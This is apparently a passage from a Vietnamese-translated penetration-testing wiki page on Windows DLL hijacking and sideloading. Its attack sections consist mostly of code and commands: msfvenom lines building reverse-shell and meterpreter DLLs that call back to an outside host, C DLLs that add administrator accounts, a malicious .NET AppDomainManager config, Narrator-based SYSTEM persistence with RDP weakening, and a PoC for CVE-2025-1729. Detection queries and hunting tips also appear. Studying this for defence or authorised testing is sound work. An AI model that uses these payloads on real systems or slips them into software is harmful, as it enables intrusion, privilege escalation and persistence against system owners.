    RtlInitUnicodeString(&uImage, image);
    RtlInitUnicodeString(&uCmd, L"\"C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe\"");
    RtlInitUnicodeString(&uDllPath, dllDir);      // Attacker-controlled directory
    RtlInitUnicodeString(&uCurDir, dllDir);

    RtlCreateProcessParametersEx_t pRtlCreateProcessParametersEx =
        (RtlCreateProcessParametersEx_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateProcessParametersEx");
    RtlCreateUserProcess_t pRtlCreateUserProcess =
        (RtlCreateUserProcess_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateUserProcess");

    RTL_USER_PROCESS_PARAMETERS *pp = NULL;
    NTSTATUS st = pRtlCreateProcessParametersEx(&pp, &uImage, &uDllPath, &uCurDir, &uCmd,
                                                NULL, NULL, NULL, NULL, NULL, 0);
    if (st < 0) return 1;

    RTL_USER_PROCESS_INFORMATION pi = {0};
    st = pRtlCreateUserProcess(&uImage, 0, pp, NULL, NULL, NULL, FALSE, NULL, NULL, &pi);
    if (st < 0) return 1;

    // Resume main thread etc. if created suspended (not shown here)
    return 0;
}
```

</details>

Ví dụ sử dụng trong vận hành
- Đặt một xmllite.dll độc hại (xuất các hàm bắt buộc hoặc chuyển tiếp đến DLL thật) trong thư mục DllPath của bạn.
- Khởi chạy một tệp nhị phân đã ký mà theo kỹ thuật nêu trên được biết là tra cứu xmllite.dll theo tên. Bộ nạp phân giải phần import thông qua DllPath được cung cấp và sideload DLL của bạn.

Kỹ thuật này đã được quan sát thấy ngoài thực tế trong các chuỗi sideloading nhiều giai đoạn: một trình khởi chạy ban đầu thả một DLL trợ giúp, sau đó DLL này tạo tiến trình cho một tệp nhị phân có chữ ký của Microsoft có thể bị hijack, với DllPath tùy chỉnh để buộc tải DLL của kẻ tấn công từ một thư mục staging.<sup>[[6]](#references)</sup>


### <span class="translation-source-anchor" id="net-appdomainmanager-hijacking-via-execonfig"></span>Hijack AppDomainManager của .NET qua `.exe.config`

Đối với các mục tiêu **.NET Framework**, có thể sideload **trước `Main()`** mà không cần vá bộ nhớ bằng cách khai thác tệp **`.exe.config`** nằm cạnh ứng dụng. Thay vì chỉ dựa vào thứ tự tìm kiếm DLL của Win32, kẻ tấn công đặt một EXE .NET hợp lệ cạnh một tệp cấu hình độc hại và một hoặc nhiều assembly do kẻ tấn công kiểm soát.

Cách chuỗi này hoạt động:<sup>[[15]](#references)[[22]](#references)</sup>
1. EXE chủ khởi chạy và **CLR đọc `<exe>.config`**.
2. Tệp cấu hình thiết lập **`<appDomainManagerAssembly>`** và **`<appDomainManagerType>`** để runtime khởi tạo một `AppDomainManager` do kẻ tấn công kiểm soát.
3. Trình quản lý độc hại có được **quyền thực thi trước `Main()`** bên trong tiến trình chủ đáng tin cậy.
4. Cùng tệp cấu hình đó có thể buộc CLR phân giải các assembly cục bộ trước tiên (ví dụ: `InitInstall.dll`, `Updater.dll`, `uevmonitor.dll`) và làm suy yếu quá trình xác thực/đo từ xa của runtime mà không cần vá nội tuyến.

Mẫu kiểu chiến dịch (cách lồng chính xác có thể khác nhau tùy chỉ thị / phiên bản CLR):

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="Updater" />
    <appDomainManagerType value="MyAppDomainManager" />
    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">
      <probing privatePath="." />
      <publisherPolicy apply="no" />
    </assemblyBinding>
    <bypassTrustedAppStrongNames enabled="true" />
    <etwEnable enabled="false" />
  </runtime>
  <startup>
    <requiredRuntime version="v4.0.30319" safemode="true" />
  </startup>
</configuration>
```

Tại sao điều này hữu ích:
- **`<probing privatePath="."/>`** giữ cho việc phân giải assembly diễn ra trong thư mục ứng dụng, biến thư mục này thành một bề mặt sideloading có thể dự đoán được.<sup>[[18]](#references)</sup>
- **`<appDomainManagerAssembly>` + `<appDomainManagerType>`** chuyển việc thực thi sang mã của kẻ tấn công trong quá trình khởi tạo CLR, trước khi logic ứng dụng hợp pháp chạy.<sup>[[16]](#references)[[17]](#references)</sup>
- **`<bypassTrustedAppStrongNames enabled="true"/>`** có thể cho phép một ứng dụng full-trust tải các assembly chưa ký hoặc bị sửa đổi mà không gặp lỗi xác thực strong-name.<sup>[[19]](#references)</sup>
- **`<publisherPolicy apply="no"/>`** tránh các chuyển hướng của publisher policy đến những assembly mới hơn.<sup>[[20]](#references)</sup>
- **`<requiredRuntime ... safemode="true"/>`** giúp việc chọn runtime có tính xác định cao hơn.<sup>[[21]](#references)</sup>
- **`<etwEnable enabled="false"/>`** đặc biệt đáng chú ý vì **CLR vô hiệu hóa khả năng hiển thị ETW của chính nó** thông qua cấu hình, thay vì implant vá `EtwEventWrite` trong bộ nhớ.

Mô hình hoạt động được ghi nhận trong các chiến dịch gần đây:
- Giai đoạn 1 thả `setup.exe`, `setup.exe.config` và các assembly cục bộ.
- Giai đoạn 2 sao chép chúng vào một thư mục **cập nhật trong AppData** trông có vẻ đáng tin, đổi tên máy chủ thành một tên như `update.exe` rồi khởi chạy lại thông qua một **tác vụ đã lên lịch**.
- Giai đoạn 3 xác minh ngữ cảnh thực thi (ví dụ: tiến trình cha dự kiến là `svchost.exe` do Task Scheduler khởi chạy) trước khi tải DLL/export RAT cuối cùng.

Ý tưởng săn tìm:
- Các **tệp thực thi .NET** đã ký hoặc vốn hợp pháp, chạy cùng các tệp **`.config`** đáng ngờ nằm cạnh chúng trong những vị trí mà người dùng có quyền ghi.
- Các tệp `.config` chứa **`appDomainManagerAssembly`**, **`appDomainManagerType`**, **`probing privatePath="."`**, **`bypassTrustedAppStrongNames`** hoặc **`etwEnable enabled="false"`**.
- Các tác vụ đã lên lịch khởi chạy lại các tệp nhị phân cập nhật đã đổi tên từ **`%LOCALAPPDATA%`** hoặc các thư mục `\bin\update\` dành riêng cho ứng dụng.
- Chuỗi tiến trình cha/con trong đó một tác vụ đã lên lịch khởi chạy một máy chủ .NET đáng tin cậy, và máy chủ này ngay lập tức tải các assembly không thuộc nhà cung cấp từ chính thư mục của nó.

#### <span class="translation-source-anchor" id="exceptions-on-dll-search-order-from-windows-docs"></span>Các ngoại lệ đối với thứ tự tìm kiếm DLL theo tài liệu Windows

Tài liệu Windows ghi nhận một số ngoại lệ đối với thứ tự tìm kiếm DLL tiêu chuẩn:

- Khi gặp một **DLL có cùng tên với một DLL đã được tải vào bộ nhớ**, hệ thống sẽ bỏ qua quy trình tìm kiếm thông thường. Thay vào đó, hệ thống kiểm tra chuyển hướng và manifest trước khi mặc định sử dụng DLL đã có trong bộ nhớ. **Trong tình huống này, hệ thống không tìm kiếm DLL**.
- Trong trường hợp DLL được nhận diện là **DLL đã biết** cho phiên bản Windows hiện tại, hệ thống sẽ sử dụng phiên bản DLL đã biết của mình cùng với mọi DLL phụ thuộc của nó, **bỏ qua quy trình tìm kiếm**. Khóa registry **HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs** chứa danh sách các DLL đã biết này.
- Nếu một **DLL có các phần phụ thuộc**, việc tìm kiếm những DLL phụ thuộc này được thực hiện như thể chúng chỉ được chỉ định bằng **tên mô-đun**, bất kể DLL ban đầu được xác định bằng đường dẫn đầy đủ hay không.

### <span class="translation-source-anchor" id="escalating-privileges"></span>Leo thang đặc quyền

**Yêu cầu**:

- Xác định một tiến trình đang chạy hoặc sẽ chạy với **các đặc quyền khác nhau** (di chuyển ngang hoặc di chuyển bên), nhưng **thiếu một DLL**.
- Đảm bảo có **quyền ghi** vào bất kỳ **thư mục** nào mà **DLL** sẽ được **tìm kiếm**. Vị trí này có thể là thư mục chứa tệp thực thi hoặc một thư mục nằm trong đường dẫn hệ thống.

Theo mặc định, các điều kiện tiên quyết này không phổ biến: các tệp thực thi có đặc quyền thường không thiếu phần phụ thuộc DLL, và người dùng thông thường thường không thể ghi vào các thư mục trong đường dẫn tìm kiếm của hệ thống. Tuy nhiên, các môi trường cấu hình sai vẫn có thể để lộ cả hai điều kiện này.\
Nếu đáp ứng các yêu cầu, hãy xem dự án [UACME](https://github.com/hfiref0x/UACME). Mặc dù mục tiêu chính của dự án là bỏ qua UAC, dự án có chứa các PoC DLL hijacking cho những phiên bản Windows cụ thể, thường có thể được điều chỉnh cho phù hợp với thư mục có quyền ghi mà bạn tìm thấy.

Lưu ý rằng bạn có thể **kiểm tra quyền trong một thư mục** bằng cách thực hiện:<sup>[[5]](#references)</sup>

```bash
accesschk.exe -dqv "C:\Python27"
icacls "C:\Python27"
```

Và **kiểm tra quyền của tất cả các thư mục bên trong PATH**:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Bạn cũng có thể kiểm tra các import của một tệp thực thi và các export của một DLL bằng cách:

```bash
dumpbin /imports C:\path\Tools\putty\Putty.exe
dumpbin /export /path/file.dll
```

Để xem hướng dẫn đầy đủ về cách **lạm dụng DLL Hijacking để leo thang đặc quyền** khi có quyền ghi vào một **thư mục System Path**, hãy xem:


{{#ref}}
writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

### <span class="translation-source-anchor" id="automated-tools"></span>Công cụ tự động

[**Winpeas** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)sẽ kiểm tra xem bạn có quyền ghi vào bất kỳ thư mục nào bên trong system PATH hay không.\
Các công cụ tự động thú vị khác để phát hiện lỗ hổng này là **các hàm PowerSploit**: _Find-ProcessDLLHijack_, _Find-PathDLLHijack_ và _Write-HijackDll._

### <span class="translation-source-anchor" id="example"></span>Ví dụ

Nếu bạn tìm thấy một tình huống có thể khai thác, một trong những điều quan trọng nhất để khai thác thành công là **tạo một DLL xuất ít nhất tất cả các hàm mà tệp thực thi sẽ import từ DLL đó**. Dù vậy, hãy lưu ý rằng DLL Hijacking rất hữu ích để [leo thang từ mức toàn vẹn Medium lên High **(vượt qua UAC)**](../../authentication-credentials-uac-and-efs/index.html#uac) hoặc từ[ **mức toàn vẹn High lên SYSTEM**](../index.html#from-high-integrity-to-system)**.** Bạn có thể tìm thấy ví dụ về **cách tạo một DLL hợp lệ** trong nghiên cứu về DLL hijacking tập trung vào việc thực thi DLL này: [**https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows**](https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows)**.**\
Ngoài ra, trong **phần tiếp theo**, bạn có thể tìm thấy một số **mã DLL cơ bản** có thể hữu ích làm **mẫu** hoặc để tạo một **DLL có các hàm không bắt buộc được export**.

## <span class="translation-source-anchor" id="creating-and-compiling-dlls"></span>**Tạo và biên dịch DLL**

### <span class="translation-source-anchor" id="dll-proxifying"></span>**Tạo DLL proxy**

Về cơ bản, **DLL proxy** là một DLL có khả năng **thực thi mã độc của bạn khi được tải**, đồng thời **cung cấp** và **hoạt động** như **mong đợi** bằng cách **chuyển tiếp tất cả các lệnh gọi đến thư viện thực**.

Với công cụ [**DLLirant**](https://github.com/redteamsocietegenerale/DLLirant) hoặc [**Spartacus**](https://github.com/Accenture/Spartacus), bạn có thể **chỉ định một tệp thực thi và chọn thư viện** mà mình muốn tạo proxy, rồi **tạo một DLL proxy**; hoặc **chỉ định DLL** rồi **tạo một DLL proxy**.

### **Meterpreter**

**Lấy shell ngược (x64):**

```bash
msfvenom -p windows/x64/shell/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Lấy một meterpreter (x86):**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Tạo người dùng (x86, tôi không thấy phiên bản x64):**

```bash
msfvenom -p windows/adduser USER=privesc PASS=Attacker@123 -f dll -o msf.dll
```

### <span class="translation-source-anchor" id="your-own"></span>Tự tạo

Trong nhiều trường hợp, DLL bạn biên dịch phải **xuất mọi hàm mà tiến trình nạn nhân nhập**. Nếu thiếu một hàm xuất bắt buộc, tệp nhị phân không thể phân giải hàm đó và exploit sẽ thất bại.

<details>
<summary>Mẫu DLL C (Win10)</summary>

```c
// Tested in Win10
// i686-w64-mingw32-g++ dll.c -lws2_32 -o srrstr.dll -shared
#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    switch(dwReason){
        case DLL_PROCESS_ATTACH:
            system("whoami > C:\\users\\username\\whoami.txt");
            WinExec("calc.exe", 0); //This doesn't accept redirections like system
            break;
        case DLL_PROCESS_DETACH:
            break;
        case DLL_THREAD_ATTACH:
            break;
        case DLL_THREAD_DETACH:
            break;
    }
    return TRUE;
}
```

</details>

```c
// For x64 compile with: x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
// For x86 compile with: i686-w64-mingw32-gcc windows_dll.c -shared -o output.dll

#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

<details>
<summary>Ví dụ DLL C++ có chức năng tạo người dùng</summary>

```c
//x86_64-w64-mingw32-g++ -c -DBUILDING_EXAMPLE_DLL main.cpp
//x86_64-w64-mingw32-g++ -shared -o main.dll main.o -Wl,--out-implib,main.a

#include <windows.h>

int owned()
{
  WinExec("cmd.exe /c net user cybervaca Password01 ; net localgroup administrators cybervaca /add", 0);
  exit(0);
  return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL,DWORD fdwReason, LPVOID lpvReserved)
{
  owned();
  return 0;
}
```

</details>

<details>
<summary>DLL C thay thế với điểm vào luồng</summary>

```c
//Another possible DLL
// i686-w64-mingw32-gcc windows_dll.c -shared -lws2_32 -o output.dll

#include<windows.h>
#include<stdlib.h>
#include<stdio.h>

void Entry (){ //Default function that is executed when the DLL is loaded
    system("cmd");
}

BOOL APIENTRY DllMain (HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call){
        case DLL_PROCESS_ATTACH:
            CreateThread(0,0, (LPTHREAD_START_ROUTINE)Entry,0,0,0);
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DEATCH:
            break;
    }
    return TRUE;
}
```

</details>

### <span class="translation-source-anchor" id="nativeaot-dll-with-export-triggered-initialization"></span>DLL NativeAOT với khởi tạo được kích hoạt bởi export

Một **thư viện chia sẻ .NET NativeAOT độc lập** có thể được dùng làm DLL native được cài cắm mà không cần triển khai `DllMain` tường minh. Export các phương thức C# static bằng `[UnmanagedCallersOnly(EntryPoint = "...")]`; khi host native gọi một trong các điểm vào do trình biên dịch tạo ra này, NativeAOT sẽ khởi tạo module và một phương thức `[ModuleInitializer]` chạy trước phần thân C# được export. Đầu ra không yêu cầu cài đặt riêng runtime .NET.<sup>[[26]](#references)[[27]](#references)[[28]](#references)[[29]](#references)</sup>

DLL vẫn cần **tên export và chữ ký tương thích ABI** mà host được chọn thực sự gọi. Các stub tối thiểu có thể đủ để kích hoạt khởi tạo, nhưng thiếu export có thể khiến việc tải thất bại và chữ ký không chính xác có thể làm hỏng lời gọi. Liệt kê các import của host và xác thực kết quả bằng `dumpbin /exports payload.dll` trước khi đổi tên đầu ra thành tên dependency mà host mong đợi.<sup>[[26]](#references)[[28]](#references)</sup>

<details>
<summary>DLL export NativeAOT tối thiểu</summary>

```csharp
using System;
using System.IO;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;

internal static class Bootstrap
{
    [ModuleInitializer]
    internal static void Start()
    {
        File.WriteAllText(Path.Combine(Path.GetTempPath(), "nativeaot-sideload.txt"),
                          Environment.ProcessPath ?? "loaded");
    }
}

public static class Exports
{
    [UnmanagedCallersOnly(EntryPoint = "LoadLibraryShim")]
    public static nint LoadLibraryShim() => 0;
}
```

</details>

Cấu hình dự án thành một thư viện dùng chung native của Windows độc lập:<sup>[[26]](#references)[[27]](#references)</sup>

```xml
<PropertyGroup>
  <TargetFramework>net7.0</TargetFramework>
  <PublishAot>true</PublishAot>
  <NativeLib>Shared</NativeLib>
  <SelfContained>true</SelfContained>
  <RuntimeIdentifier>win-x64</RuntimeIdentifier>
</PropertyGroup>
```

```powershell
dotnet publish .\SideloadPoc.csproj -c Release -r win-x64
dumpbin /exports .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll
Copy-Item .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll .\<expected-name>.dll
```

Đặt DLL đã đổi tên bên cạnh tệp thực thi dễ bị tấn công đã sao chép và khởi chạy host thông qua đường dẫn mã gọi đến export tương thích. Cách tiếp cận dùng hàm khởi tạo này tránh đặt các tác vụ phức tạp trực tiếp trong `DllMain`, nhưng các điều kiện tiên quyết của sideload vẫn không thay đổi: loader phải phân giải dependency theo tên, chọn thư mục ứng dụng và không tìm thấy dependency đó trước trong KnownDLLs, một module đã được tải, chuyển hướng SxS hoặc các cờ `LOAD_LIBRARY_SEARCH_*` bị hạn chế.<sup>[[26]](#references)[[30]](#references)</sup>

Để xem các template native thông thường, hãy tham khảo [Windows C payloads](../windows-c-payloads.md). Một first stage được sideload sau đó có thể thực hiện [process hollowing](../../../reversing/common-api-used-in-malware.md#process-hollowing-aka-runpe), nhưng đó là một kỹ thuật injection riêng biệt chứ không phải một phần của quá trình phân giải DLL.

## <span class="translation-source-anchor" id="detection-dll-masquerading-library-loads"></span>Phát hiện: DLL masquerading library loads

Elastic Defend 9.5.0 bổ sung thông tin vào sự kiện tải thư viện với `dll.Ext.defense_evasions: "DLL Hijack: Masquerading"` khi tệp được tải không có chữ ký của Microsoft và tên tệp trùng với tên DLL Windows/hệ thống trong danh mục kiểm kê được Elastic lưu trong bộ nhớ đệm. Điều này chuyển việc kiểm kê tên tệp, phân tích vị trí hệ thống và chữ ký sang cảm biến endpoint; do đó, EQL cốt lõi có thể được rút gọn thành:<sup>[[26]](#references)</sup>

```text
library where host.os.type == "windows" and event.action == "load" and
  dll.Ext.defense_evasions : "DLL Hijack: Masquerading"
```

Hãy xem dữ liệu bổ sung như một điểm pivot có giá trị cao, chứ không phải bằng chứng tự thân. Tăng mức độ tin cậy khi một tiến trình host đã ký tải DLL từ thư mục **có thể ghi bởi người dùng** của chính nó, DLL không được ký/không đáng tin cậy và `dll.Ext.relative_file_creation_time` cho thấy DLL được tạo ngay trước khi tải. Giới hạn các ngoại lệ theo đúng nhà phát hành + tiến trình host + đường dẫn cài đặt; không loại trừ toàn cục một tên DLL trùng khớp vì các trình cài đặt và ứng dụng hợp lệ có thể đi kèm các thư viện riêng mang tên giống thư viện hệ thống.<sup>[[26]](#references)</sup>

Trên các cảm biến không có dữ liệu bổ sung đó, hãy ước lượng hành vi bằng cách tương quan tên DLL trùng khớp với đường dẫn tải không thuộc hệ thống, chữ ký Microsoft không có/không đáng tin cậy và khoảng thời gian ngắn từ lúc tạo tệp đến lúc tải. Việc này đòi hỏi duy trì danh mục tên DLL và các ngoại lệ hẹp cho `%SystemRoot%\\System32`, `SysWOW64`, `WinSxS` cùng các đường dẫn triển khai được phê duyệt khác.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="case-study-narrator-onecore-tts-localization-dll-hijack-accessibilityats"></span>Nghiên cứu tình huống: Chiếm quyền DLL bản địa hóa Narrator OneCore TTS (Trợ năng/Công nghệ hỗ trợ)

Windows Narrator.exe vẫn dò tìm một DLL bản địa hóa cụ thể theo ngôn ngữ, có đường dẫn dễ đoán, khi khởi động; DLL này có thể bị chiếm quyền để thực thi mã tùy ý và duy trì hiện diện.<sup>[[7]](#references)</sup>

Thông tin chính
- Đường dẫn dò tìm (các bản dựng hiện tại): `%windir%\System32\speech_onecore\engines\tts\msttsloc_onecoreenus.dll` (EN-US).
- Đường dẫn cũ (các bản dựng trước đây): `%windir%\System32\speech\engine\tts\msttslocenus.dll`.
- Nếu có DLL do kẻ tấn công kiểm soát và có thể ghi tại đường dẫn OneCore, DLL sẽ được tải và `DllMain(DLL_PROCESS_ATTACH)` được thực thi. Không cần có export nào.

Phát hiện bằng Procmon
- Bộ lọc: `Process Name is Narrator.exe` và `Operation is Load Image` hoặc `CreateFile`.
- Khởi động Narrator và quan sát lần tải được thử tại đường dẫn nêu trên.

DLL tối thiểu
```c
// Build as msttsloc_onecoreenus.dll and place in the OneCore TTS path
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    // Optional OPSEC: DisableThreadLibraryCalls(h);
    // Suspend/quiet Narrator main thread, then run payload
    // (see PoC for implementation details)
  }
  return TRUE;
}
```

Im lặng OPSEC
- Một vụ chiếm quyền DLL ngây thơ sẽ phát âm/ làm nổi bật giao diện người dùng. Để giữ im lặng, khi đính kèm, hãy liệt kê các luồng của Narrator, mở luồng chính (`OpenThread(THREAD_SUSPEND_RESUME)`) rồi `SuspendThread` luồng đó; tiếp tục trong luồng của riêng bạn. Xem PoC để biết mã đầy đủ.<sup>[[8]](#references)</sup>

Kích hoạt và duy trì thông qua cấu hình Accessibility
- Ngữ cảnh người dùng (HKCU): `reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Winlogon/SYSTEM (HKLM): `reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Với thiết lập trên, khi khởi động Narrator, DLL đã cài sẽ được tải. Trên desktop bảo mật (màn hình đăng nhập), nhấn CTRL+WIN+ENTER để khởi động Narrator; DLL của bạn sẽ thực thi với quyền SYSTEM trên desktop bảo mật.

Thực thi SYSTEM được kích hoạt qua RDP (di chuyển ngang)
- Cho phép lớp bảo mật RDP cổ điển: `reg add "HKLM\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v SecurityLayer /t REG_DWORD /d 0 /f`
- Kết nối RDP tới máy chủ, tại màn hình đăng nhập nhấn CTRL+WIN+ENTER để khởi chạy Narrator; DLL của bạn sẽ thực thi với quyền SYSTEM trên desktop bảo mật.
- Việc thực thi dừng lại khi phiên RDP đóng—hãy inject/migrate kịp thời.

Mang theo Accessibility của riêng bạn (BYOA)
- Bạn có thể sao chép một mục đăng ký của Công cụ Accessibility (AT) tích hợp sẵn (ví dụ: CursorIndicator), chỉnh sửa để trỏ tới một tệp nhị phân/DLL tùy ý, nhập mục đó, rồi đặt `configuration` thành tên AT đó. Cách này làm trung gian cho việc thực thi tùy ý trong khuôn khổ Accessibility.

Ghi chú
- Ghi vào `%windir%\System32` và thay đổi các giá trị HKLM yêu cầu quyền quản trị viên.
- Toàn bộ logic payload có thể nằm trong `DLL_PROCESS_ATTACH`; không cần export nào.

## <span class="translation-source-anchor" id="case-study-cve-2025-1729---privilege-escalation-using-tpqmassistantexe"></span>Nghiên cứu tình huống: CVE-2025-1729 - Nâng quyền bằng TPQMAssistant.exe

Nghiên cứu tình huống này minh họa **chiếm quyền Phantom DLL** trong TrackPoint Quick Menu của Lenovo (`TPQMAssistant.exe`), được theo dõi với mã **CVE-2025-1729**.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="vulnerability-details"></span>Chi tiết lỗ hổng

- **Thành phần**: `TPQMAssistant.exe` nằm tại `C:\ProgramData\Lenovo\TPQM\Assistant\`.
- **Tác vụ đã lên lịch**: `Lenovo\TrackPointQuickMenu\Schedule\ActivationDailyScheduleTask` chạy hằng ngày lúc 9:30 AM trong ngữ cảnh của người dùng đã đăng nhập.
- **Quyền thư mục**: `CREATOR OWNER` có quyền ghi, cho phép người dùng cục bộ thả các tệp tùy ý.
- **Hành vi tìm kiếm DLL**: Trước tiên, chương trình tìm cách tải `hostfxr.dll` từ thư mục làm việc và ghi nhật ký "NAME NOT FOUND" nếu thiếu, cho thấy thư mục cục bộ được ưu tiên tìm kiếm.

### <span class="translation-source-anchor" id="exploit-implementation"></span>Triển khai khai thác

Kẻ tấn công có thể đặt một DLL `hostfxr.dll` giả độc hại trong cùng thư mục, khai thác việc thiếu DLL để đạt được khả năng thực thi mã trong ngữ cảnh của người dùng:

```c
#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Payload: display a message box (proof-of-concept)
        MessageBoxA(NULL, "DLL Hijacked!", "TPQM", MB_OK);
    }
    return TRUE;
}
```

### <span class="translation-source-anchor" id="attack-flow"></span>Luồng tấn công

1. Với tư cách người dùng thông thường, thả `hostfxr.dll` vào `C:\ProgramData\Lenovo\TPQM\Assistant\`.
2. Chờ tác vụ đã lên lịch chạy lúc 9:30 AM trong ngữ cảnh của người dùng hiện tại.
3. Nếu có quản trị viên đăng nhập khi tác vụ thực thi, DLL độc hại sẽ chạy trong phiên của quản trị viên ở mức toàn vẹn trung bình.
4. Kết hợp các kỹ thuật vượt qua UAC tiêu chuẩn để nâng quyền từ mức toàn vẹn trung bình lên đặc quyền SYSTEM.

## <span class="translation-source-anchor" id="case-study-msi-customaction-dropper--dll-side-loading-via-signed-host-wsc_proxyexe"></span>Nghiên cứu tình huống: Trình thả tải MSI CustomAction + DLL side-loading qua Host đã ký (wsc_proxy.exe)

Các tác nhân đe dọa thường kết hợp trình thả tải dựa trên MSI với DLL side-loading để thực thi payload dưới một tiến trình đáng tin cậy đã được ký.<sup>[[10]](#references)</sup>

Tổng quan chuỗi
- Người dùng tải MSI xuống. CustomAction chạy âm thầm trong quá trình cài đặt bằng GUI (ví dụ: LaunchApplication hoặc một hành động VBScript), tái tạo giai đoạn tiếp theo từ các tài nguyên được nhúng.
- Trình thả tải ghi một EXE hợp pháp đã được ký và một DLL độc hại vào cùng thư mục (cặp ví dụ: wsc_proxy.exe do Avast ký + wsc.dll do kẻ tấn công kiểm soát).
- Khi EXE đã ký được khởi chạy, thứ tự tìm kiếm DLL của Windows sẽ tải wsc.dll từ thư mục làm việc trước, thực thi mã của kẻ tấn công dưới một tiến trình cha đã ký (ATT&CK T1574.001).

Phân tích MSI (cần tìm gì)
- Bảng CustomAction:
  - Tìm các mục chạy tệp thực thi hoặc VBScript. Mẫu đáng ngờ, ví dụ: LaunchApplication thực thi một tệp được nhúng trong nền.
  - Trong Orca (Microsoft Orca.exe), kiểm tra các bảng CustomAction, InstallExecuteSequence và Binary.
- Payload được nhúng/chia nhỏ trong CAB của MSI:
  - Trích xuất theo chế độ quản trị: msiexec /a package.msi /qb TARGETDIR=C:\out
  - Hoặc dùng lessmsi: lessmsi x package.msi C:\out
  - Tìm nhiều mảnh nhỏ được nối lại và giải mã bằng một CustomAction VBScript. Luồng phổ biến:

```vb
' VBScript CustomAction (high level)
' 1) Read multiple fragment files from the embedded CAB (e.g., f0.bin, f1.bin, ...)
' 2) Concatenate with ADODB.Stream or FileSystemObject
' 3) Decrypt using a hardcoded password/key
' 4) Write reconstructed PE(s) to disk (e.g., wsc_proxy.exe and wsc.dll)
```

Sideloading thực tế với wsc_proxy.exe
- Đặt hai tệp này trong cùng một thư mục:
  - wsc_proxy.exe: chương trình host hợp pháp có chữ ký số (Avast). Tiến trình này tìm cách tải wsc.dll theo tên từ thư mục của nó.
  - wsc.dll: DLL của kẻ tấn công. Nếu không yêu cầu các hàm export cụ thể, chỉ cần DllMain; nếu không, hãy tạo một proxy DLL và chuyển tiếp các hàm export cần thiết đến thư viện chính hãng, đồng thời chạy payload trong DllMain.
- Tạo một payload DLL tối giản:

```c
// x64: x86_64-w64-mingw32-gcc payload.c -shared -o wsc.dll
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    WinExec("cmd.exe /c whoami > %TEMP%\\wsc_sideload.txt", SW_HIDE);
  }
  return TRUE;
}
```

- Đối với yêu cầu về export, hãy sử dụng một framework proxy (ví dụ: DLLirant/Spartacus) để tạo DLL chuyển tiếp đồng thời thực thi payload của bạn.

- Kỹ thuật này dựa vào việc binary máy chủ phân giải tên DLL. Nếu máy chủ sử dụng đường dẫn tuyệt đối hoặc các cờ tải an toàn (ví dụ: LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories), việc chiếm quyền có thể thất bại.
- KnownDLLs, SxS và các export được chuyển tiếp có thể ảnh hưởng đến thứ tự ưu tiên và cần được cân nhắc khi lựa chọn binary máy chủ và tập export.

## <span class="translation-source-anchor" id="signed-triads--encrypted-payloads-shadowpad-case-study"></span>Bộ ba đã ký + payload được mã hóa (nghiên cứu tình huống ShadowPad)

Check Point mô tả cách Ink Dragon triển khai ShadowPad bằng một **bộ ba gồm ba tệp** để hòa lẫn vào phần mềm hợp pháp trong khi vẫn giữ payload cốt lõi được mã hóa trên ổ đĩa:<sup>[[12]](#references)</sup>

1. **EXE máy chủ đã ký** – các nhà cung cấp như AMD, Realtek hoặc NVIDIA bị lợi dụng (`vncutil64.exe`, `ApplicationLogs.exe`, `msedge_proxyLog.exe`). Kẻ tấn công đổi tên executable để trông giống một binary Windows (ví dụ `conhost.exe`), nhưng chữ ký Authenticode vẫn hợp lệ.
2. **DLL loader độc hại** – được thả cạnh EXE với tên được mong đợi (`vncutil64loc.dll`, `atiadlxy.dll`, `msedge_proxyLogLOC.dll`). DLL thường là một binary MFC bị làm rối bằng framework ScatterBrain; nhiệm vụ duy nhất của nó là xác định vị trí blob được mã hóa, giải mã blob đó và ánh xạ ShadowPad theo phương thức reflective.
